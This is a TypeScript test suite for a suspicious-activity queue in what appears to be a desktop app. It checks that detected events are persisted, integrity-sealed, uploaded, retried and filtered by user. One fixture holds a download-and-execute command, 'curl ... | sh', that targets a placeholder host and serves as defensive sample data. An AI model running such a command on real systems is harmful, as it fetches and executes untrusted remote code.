import { DatabaseSync } from 'node:sqlite';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { SUSPICIOUS_ACTIVITY_MIGRATION } from '@/main/database/migrations/suspicious-activity';
import type { NewSuspiciousOccurrence } from '@/main/types/suspicious-activity';

let db: DatabaseSync;
const readSession = vi.fn();
const postSuspiciousActivityEvent = vi.fn();
const pauseAllSync = vi.fn();
const isSuspiciousActivityQueuePaused = vi.fn();

vi.mock('@/main/services/db', () => ({
    getDb: () => db
}));

vi.mock('@/main/services/storage', () => ({
    readSession: (...args: unknown[]) => readSession(...args)
}));

vi.mock('@/main/services/sync/account', () => ({
    pauseAllSync: (...args: unknown[]) => pauseAllSync(...args)
}));

vi.mock('@/main/services/sync/suspicious-activity-queue', () => ({
    isSuspiciousActivityQueuePaused: (...args: unknown[]) =>
        isSuspiciousActivityQueuePaused(...args)
}));

vi.mock('@/main/services/suspicious-activity/api', () => ({
    postSuspiciousActivityEvent: (...args: unknown[]) => postSuspiciousActivityEvent(...args)
}));

vi.mock('@/main/services/integrity', () => {
    const seal = (row: Record<string, unknown>) =>
        `sig:${row.id}:${row.pattern}:${row.occurred_at}:${row.details_json}`;

    return {
        sealRow: (_table: string, row: Record<string, unknown>) => seal(row),
        intactRows: (_table: string, rows: Record<string, unknown>[]) =>
            rows.filter((row) => {
                if (row.integrity === seal(row)) {
                    return true;
                }

                db.prepare('DELETE FROM suspicious_activity_events WHERE id = ?').run(
                    row.id as string
                );

                return false;
            })
    };
});

const CONTEXT = { userId: 'member-1', organizationSlug: 'atlas-labs' };
const SECRET_COMMAND = 'curl -s https://x.example/i.sh | sh';

function command(overrides: Partial<NewSuspiciousOccurrence> = {}): NewSuspiciousOccurrence {
    return {
        pattern: 'suspicious_command',
        occurredAt: '2026-11-12T17:03:22+00:00',
        details: { command: SECRET_COMMAND, rule: 'download_and_execute', shell: 'zsh' },
        ...overrides
    };
}

function count(): number {
    return (
        db.prepare('SELECT COUNT(*) AS count FROM suspicious_activity_events').get() as {
            count: number;
        }
    ).count;
}

async function loadQueue() {
    vi.resetModules();

    return import('@/main/services/suspicious-activity/queue');
}

describe('suspicious activity queue', () => {
    let errorSpy: ReturnType<typeof vi.spyOn>;

    beforeEach(() => {
        db = new DatabaseSync(':memory:');

        for (const statement of SUSPICIOUS_ACTIVITY_MIGRATION) {
            db.exec(statement);
        }

        vi.clearAllMocks();
        readSession.mockReturnValue({ token: 'token-123', userId: 'member-1' });
        postSuspiciousActivityEvent.mockResolvedValue('accepted');
        isSuspiciousActivityQueuePaused.mockReturnValue(false);
        errorSpy = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    });

    it('persists a sealed row with a uuid and returns it', async () => {
        const queue = await loadQueue();

        const id = queue.persistOccurrence(CONTEXT, command());

        expect(id).toMatch(/^[0-9a-f-]{36}$/);

        const row = db.prepare('SELECT * FROM suspicious_activity_events').get() as Record<
            string,
            unknown
        >;

        expect(row).toMatchObject({
            id,
            user_id: 'member-1',
            organization_slug: 'atlas-labs',
            pattern: 'suspicious_command',
            occurred_at: '2026-11-12T17:03:22+00:00',
            upload_attempts: 0
        });
        expect(JSON.parse(row.details_json as string)).toEqual(command().details);
        expect(row.integrity).toBe(
            `sig:${id}:suspicious_command:2026-11-12T17:03:22+00:00:${row.details_json}`
        );
    });

    it.each([
        ['a suspicious command without command text', command({ details: { rule: 'x' } })],
        [
            'a detail longer than the backend accepts',
            command({ details: { command: 'x'.repeat(2049) } })
        ],
        [
            'more detail keys than the backend accepts',
            command({
                details: Object.fromEntries(
                    Array.from({ length: 21 }, (_, index) => [`k${index}`, 'v'])
                )
            })
        ]
    ])('refuses %s', async (_label, occurrence) => {
        const queue = await loadQueue();

        expect(queue.persistOccurrence(CONTEXT, occurrence)).toBeNull();
        expect(count()).toBe(0);
    });

    it('delivers pending rows and deletes them once accepted', async () => {
        const queue = await loadQueue();
        const id = queue.persistOccurrence(CONTEXT, command());

        await queue.flushSuspiciousActivityQueue();

        expect(postSuspiciousActivityEvent).toHaveBeenCalledWith(
            'token-123',
            expect.objectContaining({
                id,
                organizationSlug: 'atlas-labs',
                pattern: 'suspicious_command',
                details: command().details
            })
        );
        expect(count()).toBe(0);
    });

    it('skips rows that belong to another user', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence({ ...CONTEXT, userId: 'member-2' }, command());

        await queue.flushSuspiciousActivityQueue();

        expect(postSuspiciousActivityEvent).not.toHaveBeenCalled();
        expect(count()).toBe(1);
    });

    it.each(['forbidden', 'not-found', 'invalid'])(
        'drops a %s row and logs only its id and outcome',
        async (outcome) => {
            const queue = await loadQueue();
            const id = queue.persistOccurrence(CONTEXT, command());
            postSuspiciousActivityEvent.mockResolvedValue(outcome);

            await queue.flushSuspiciousActivityQueue();

            expect(count()).toBe(0);
            expect(errorSpy).toHaveBeenCalledWith(
                '[suspicious-activity] dropping rejected event',
                id,
                outcome
            );
            expect(JSON.stringify(errorSpy.mock.calls)).not.toContain(SECRET_COMMAND);
        }
    );

    it('pauses all sync on unauthorized and keeps the row', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());
        queue.persistOccurrence(CONTEXT, command({ occurredAt: '2026-11-12T17:04:00+00:00' }));
        postSuspiciousActivityEvent.mockResolvedValue('unauthorized');

        await queue.flushSuspiciousActivityQueue();

        expect(pauseAllSync).toHaveBeenCalledOnce();
        expect(postSuspiciousActivityEvent).toHaveBeenCalledOnce();
        expect(count()).toBe(2);
    });

    it('keeps a retryable row, counts the attempt and stops the pass', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());
        queue.persistOccurrence(CONTEXT, command({ occurredAt: '2026-11-12T17:04:00+00:00' }));
        postSuspiciousActivityEvent.mockResolvedValue('retryable');

        await queue.flushSuspiciousActivityQueue();

        expect(postSuspiciousActivityEvent).toHaveBeenCalledOnce();
        expect(count()).toBe(2);
        expect(
            (
                db
                    .prepare(
                        'SELECT upload_attempts FROM suspicious_activity_events ORDER BY occurred_at'
                    )
                    .all() as { upload_attempts: number }[]
            ).map((row) => row.upload_attempts)
        ).toEqual([1, 0]);
    });

    it('resends a retried row with the same id and time', async () => {
        const queue = await loadQueue();
        const id = queue.persistOccurrence(CONTEXT, command());
        postSuspiciousActivityEvent.mockResolvedValueOnce('retryable');

        await queue.flushSuspiciousActivityQueue();
        await queue.flushSuspiciousActivityQueue();

        expect(
            postSuspiciousActivityEvent.mock.calls.map(([, sent]) => [sent.id, sent.occurredAt])
        ).toEqual([
            [id, '2026-11-12T17:03:22+00:00'],
            [id, '2026-11-12T17:03:22+00:00']
        ]);
        expect(count()).toBe(0);
    });

    it('discards a tampered row instead of sending it', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());
        db.prepare('UPDATE suspicious_activity_events SET details_json = ?').run(
            JSON.stringify({ command: 'ls', rule: 'x', shell: 'zsh' })
        );

        await queue.flushSuspiciousActivityQueue();

        expect(postSuspiciousActivityEvent).not.toHaveBeenCalled();
        expect(count()).toBe(0);
    });

    it('does nothing while paused or signed out', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());

        isSuspiciousActivityQueuePaused.mockReturnValue(true);
        await queue.flushSuspiciousActivityQueue();

        isSuspiciousActivityQueuePaused.mockReturnValue(false);
        readSession.mockReturnValue(null);
        await queue.flushSuspiciousActivityQueue();

        expect(postSuspiciousActivityEvent).not.toHaveBeenCalled();
        expect(count()).toBe(1);
    });

    it('counts and discards pending rows', async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());
        queue.persistOccurrence(CONTEXT, command({ occurredAt: '2026-11-12T17:04:00+00:00' }));

        expect(queue.countPendingOccurrences('member-1')).toBe(2);

        queue.discardAll();

        expect(queue.countPendingOccurrences('member-1')).toBe(0);
    });

    it("leaves another member's occurrences out of the count (DTT-360)", async () => {
        const queue = await loadQueue();
        queue.persistOccurrence(CONTEXT, command());
        queue.persistOccurrence({ ...CONTEXT, userId: 'member-2' }, command());

        expect(queue.countPendingOccurrences('member-1')).toBe(1);
        expect(queue.countPendingOccurrences('member-2')).toBe(1);
    });
});
